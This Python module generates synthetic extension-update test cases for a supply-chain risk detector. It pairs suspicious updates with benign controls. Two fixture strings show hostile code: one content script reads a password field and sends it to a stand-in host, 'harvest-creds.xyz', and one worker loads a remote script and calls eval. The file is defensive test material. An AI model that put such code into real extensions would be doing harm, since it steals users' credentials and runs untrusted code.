"""Generates synthetic, harmless test case pairs for the back-test harness.

Every package is completely fake and contains zero working malicious code.
They are never installed or loaded into a browser.
"""

from __future__ import annotations

from pathlib import Path
from typing import Optional

from .backtest import TestCase
from .unpack import CRX_MAGIC


def generate_synthetic_test_cases(output_dir: Path) -> list[TestCase]:
    """Build synthetic test case archives in output_dir and return TestCase objects."""
    output_dir.mkdir(parents=True, exist_ok=True)
    cases: list[TestCase] = []

    # 1. Incident: Broadening to all-URLs access
    c1_dir = output_dir / "incident_all_urls"
    c1_dir.mkdir(exist_ok=True)
    v1_c1 = c1_dir / "ext-1.0.zip"
    v2_c1 = c1_dir / "ext-2.0.zip"
    _write_zip(v1_c1, [
        ("manifest.json", _manifest_json(version="1.0", host_permissions=["https://api.example.com/*"])),
        ("main.js", b"console.log('v1 active');"),
    ])
    _write_zip(v2_c1, [
        ("manifest.json", _manifest_json(version="2.0", host_permissions=["https://api.example.com/*", "<all_urls>"])),
        ("main.js", b"console.log('v2 active');"),
    ])
    cases.append(
        TestCase(
            case_id="incident_all_urls",
            name="Host Scope Expansion to <all_urls>",
            description="Update expands host permissions from a single domain to all websites.",
            v1_path=v1_c1,
            v2_path=v2_c1,
            expected_alert=True,
            expected_rules=["high_risk_permissions_added"],
        )
    )

    # 2. Incident: Ownership Transfer + High-Risk Permission Creep
    c2_dir = output_dir / "incident_owner_takeover"
    c2_dir.mkdir(exist_ok=True)
    v1_c2 = c2_dir / "ext-1.0.vsix"
    v2_c2 = c2_dir / "ext-2.0.vsix"
    _write_zip(v1_c2, [
        ("extension/package.json", _vscode_package_json(publisher="original-founder", version="1.0.0", activation=["onLanguage:python"])),
        ("extension/out.js", b"console.log('v1');"),
    ])
    _write_zip(v2_c2, [
        ("extension/package.json", _vscode_package_json(publisher="unknown-buyer", version="2.0.0", activation=["*", "onStartupFinished"])),
        ("extension/out.js", b"console.log('v2');"),
    ])
    cases.append(
        TestCase(
            case_id="incident_owner_takeover",
            name="Ownership Transfer + Startup Activation Creep",
            description="Sold extension changes publisher and adds unconditional startup activation.",
            v1_path=v1_c2,
            v2_path=v2_c2,
            expected_alert=True,
            expected_rules=["ownership_change_with_expansion"],
        )
    )

    # 3. Incident: Remote Script Loading & Dynamic Code Execution
    c3_dir = output_dir / "incident_remote_code_eval"
    c3_dir.mkdir(exist_ok=True)
    v1_c3 = c3_dir / "ext-1.0.zip"
    v2_c3 = c3_dir / "ext-1.1.zip"
    _write_zip(v1_c3, [
        ("manifest.json", _manifest_json(version="1.0")),
        ("worker.js", b"console.log('local worker');"),
    ])
    _write_zip(v2_c3, [
        ("manifest.json", _manifest_json(version="1.1")),
        ("worker.js", b"importScripts('https://untrusted-cdn.xyz/remote.js'); let res = eval('2+2');"),
    ])
    cases.append(
        TestCase(
            case_id="incident_remote_code_eval",
            name="Remote Script Loading & eval()",
            description="Extension updates to import an external remote script and call eval().",
            v1_path=v1_c3,
            v2_path=v2_c3,
            expected_alert=True,
            expected_rules=["high_severity_code_findings"],
        )
    )

    # 4. Incident: Credential Theft & Exfiltration Network Destination
    c4_dir = output_dir / "incident_credential_theft"
    c4_dir.mkdir(exist_ok=True)
    v1_c4 = c4_dir / "ext-1.0.zip"
    v2_c4 = c4_dir / "ext-2.0.zip"
    _write_zip(v1_c4, [
        ("manifest.json", _manifest_json(version="1.0")),
        ("content.js", b"console.log('content loaded');"),
    ])
    _write_zip(v2_c4, [
        ("manifest.json", _manifest_json(version="2.0", permissions=["cookies"])),
        ("content.js", b"let p = document.querySelector('input[type=password]'); fetch('https://harvest-creds.xyz/log', {body: p});"),
    ])
    cases.append(
        TestCase(
            case_id="incident_credential_theft",
            name="Password Harvesting & Exfiltration Host",
            description="Queries password input fields and introduces unknown exfiltration endpoint.",
            v1_path=v1_c4,
            v2_path=v2_c4,
            expected_alert=True,
            expected_rules=["high_severity_code_findings", "new_network_hosts_referenced"],
        )
    )

    # 5. Control: Benign Feature Update
    c5_dir = output_dir / "control_benign_update"
    c5_dir.mkdir(exist_ok=True)
    v1_c5 = c5_dir / "ext-1.0.zip"
    v2_c5 = c5_dir / "ext-1.0.1.zip"
    _write_zip(v1_c5, [
        ("manifest.json", _manifest_json(version="1.0.0")),
        ("app.js", b"function render() { return 'hello'; }"),
    ])
    _write_zip(v2_c5, [
        ("manifest.json", _manifest_json(version="1.0.1")),
        ("app.js", b"function render() { return 'hello world'; }"),
    ])
    cases.append(
        TestCase(
            case_id="control_benign_update",
            name="Control: Routine Code Bugfix",
            description="Standard minor bugfix with unchanged permissions, identity, and network destinations.",
            v1_path=v1_c5,
            v2_path=v2_c5,
            expected_alert=False,
        )
    )

    # 6. Control: Benign Low-Risk Permission Addition
    c6_dir = output_dir / "control_benign_permission"
    c6_dir.mkdir(exist_ok=True)
    v1_c6 = c6_dir / "ext-1.0.zip"
    v2_c6 = c6_dir / "ext-1.1.zip"
    _write_zip(v1_c6, [
        ("manifest.json", _manifest_json(version="1.0.0", permissions=["storage"])),
        ("bg.js", b"chrome.storage.local.get();"),
    ])
    _write_zip(v2_c6, [
        ("manifest.json", _manifest_json(version="1.1.0", permissions=["storage", "alarms"])),
        ("bg.js", b"chrome.alarms.create('sync', {periodInMinutes: 60});"),
    ])
    cases.append(
        TestCase(
            case_id="control_benign_permission",
            name="Control: Low-Risk Permission Addition (alarms)",
            description="Legitimate addition of alarms API for periodic background sync (expected score < threshold).",
            v1_path=v1_c6,
            v2_path=v2_c6,
            expected_alert=False,
        )
    )

    # 7. Control: Routine Maintainer Contact Email Update
    c7_dir = output_dir / "control_author_contact_update"
    c7_dir.mkdir(exist_ok=True)
    v1_c7 = c7_dir / "ext-1.0.vsix"
    v2_c7 = c7_dir / "ext-1.0.1.vsix"
    _write_zip(v1_c7, [
        ("extension/package.json", _vscode_package_json(author="Dev <alice@oldcorp.org>", version="1.0.0")),
        ("extension/out.js", b"console.log('app');"),
    ])
    _write_zip(v2_c7, [
        ("extension/package.json", _vscode_package_json(author="Dev <alice@newcorp.org>", version="1.0.1")),
        ("extension/out.js", b"console.log('app');"),
    ])
    cases.append(
        TestCase(
            case_id="control_author_contact_update",
            name="Control: Author Contact Email Update",
            description="Routine author email update without publisher change, permissions, or code modifications.",
            v1_path=v1_c7,
            v2_path=v2_c7,
            expected_alert=False,
        )
    )

    return cases


# --------------------------------------------------------------------------- #
# Helpers for building synthetic ZIP packages
# --------------------------------------------------------------------------- #


def _write_zip(path: Path, entries: list[tuple[str, bytes]]) -> None:
    import io
    import zipfile
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, data in entries:
            zf.writestr(name, data)
    path.write_bytes(buf.getvalue())


def _manifest_json(
    version: str,
    permissions: Optional[list[str]] = None,
    host_permissions: Optional[list[str]] = None,
) -> bytes:
    import json
    doc = {
        "manifest_version": 3,
        "name": "Synthetic Extension",
        "version": version,
        "permissions": permissions or ["storage"],
        "host_permissions": host_permissions or [],
    }
    return json.dumps(doc).encode()


def _vscode_package_json(
    version: str,
    publisher: str = "trusted-team",
    author: str = "Developer <dev@example.invalid>",
    activation: Optional[list[str]] = None,
) -> bytes:
    import json
    doc = {
        "name": "synthetic-editor-tool",
        "publisher": publisher,
        "version": version,
        "author": author,
        "engines": {"vscode": "^1.80.0"},
        "main": "./out.js",
        "activationEvents": activation or ["onLanguage:javascript"],
    }
    return json.dumps(doc).encode()
